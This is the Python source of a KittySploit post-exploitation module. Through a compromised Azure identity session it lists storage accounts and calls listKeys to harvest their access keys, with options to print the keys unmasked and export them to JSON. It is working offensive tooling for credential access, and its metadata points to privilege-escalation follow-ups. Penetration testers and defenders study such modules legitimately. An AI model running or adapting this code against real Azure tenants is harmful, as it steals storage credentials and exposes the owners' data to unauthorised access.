#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import json

from kittysploit import *
from lib.post.azure import AzurePostMixin


class Module(Post, AzurePostMixin):
    __info__ = {
        "name": "Azure Storage Account Keys",
        "description": (
            "List storage accounts and call listKeys when the identity has "
            "Microsoft.Storage/storageAccounts/listKeys/action."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.AZURE_RUN_COMMAND,
        "tags": ["azure", "cloud", "storage", "keys"],
        "agent": {
            "risk": "intrusive",
            "effects": ["credential_access", "api_request"],
            "expected_requests": 6,
            "reversible": True,
            "approval_required": True,
            "produces": ["credentials"],
            "chain": {
                "consumes_capabilities": ["cloud_identity"],
                "suggested_followups": ["post/azure/analyze/rbac_privesc_paths"],
            },
        },
    }

    account_name = OptString("", "Limit to one storage account name", False)
    show_keys = OptBool(False, "Print key material (masked by default)", False)
    max_accounts = OptInteger(20, "Maximum accounts to probe", False)
    export_json = OptString("", "Optional JSON export path", False)

    def run(self):
        try:
            accounts = self.list_storage_accounts(max_items=int(self.max_accounts or 20))
            filt = str(self.account_name or "").strip().lower()
            if filt:
                accounts = [a for a in accounts if str(a.get("name") or "").lower() == filt]
            if not accounts:
                print_warning("No storage accounts found")
                return self.module_result(success=True, data={"accounts": []})

            report = []
            print_info("=" * 80)
            print_status(f"Storage accounts: {len(accounts)}")
            for acct in accounts:
                name = acct.get("name")
                rid = acct.get("id") or ""
                print_info(f"  {name}")
                keys = self.list_storage_account_keys(rid)
                entry = {"name": name, "id": rid, "keys": []}
                if not keys:
                    print_warning("    listKeys denied or failed")
                for key in keys:
                    value = key.get("value") or ""
                    masked = value[:4] + "…" + value[-4:] if len(value) > 12 else "…"
                    row = {
                        "key_name": key.get("key_name"),
                        "permissions": key.get("permissions"),
                    }
                    if self.show_keys:
                        row["value"] = value
                    else:
                        row["value_masked"] = masked
                    entry["keys"].append(row)
                    print_success(f"    {row.get('key_name')}: {row.get('value_masked') or row.get('value', '')[:12]}")
                report.append(entry)

            if self.export_json:
                relpath = str(self.export_json).lstrip("/")
                if self.write_out_dir(relpath, json.dumps({"accounts": report}, indent=2), quiet=True):
                    print_success(f"Exported to {self.output_dir_path(relpath)}")

            return self.module_result(success=True, data={"accounts": report})
        except Exception as exc:
            print_error(str(exc))
            return False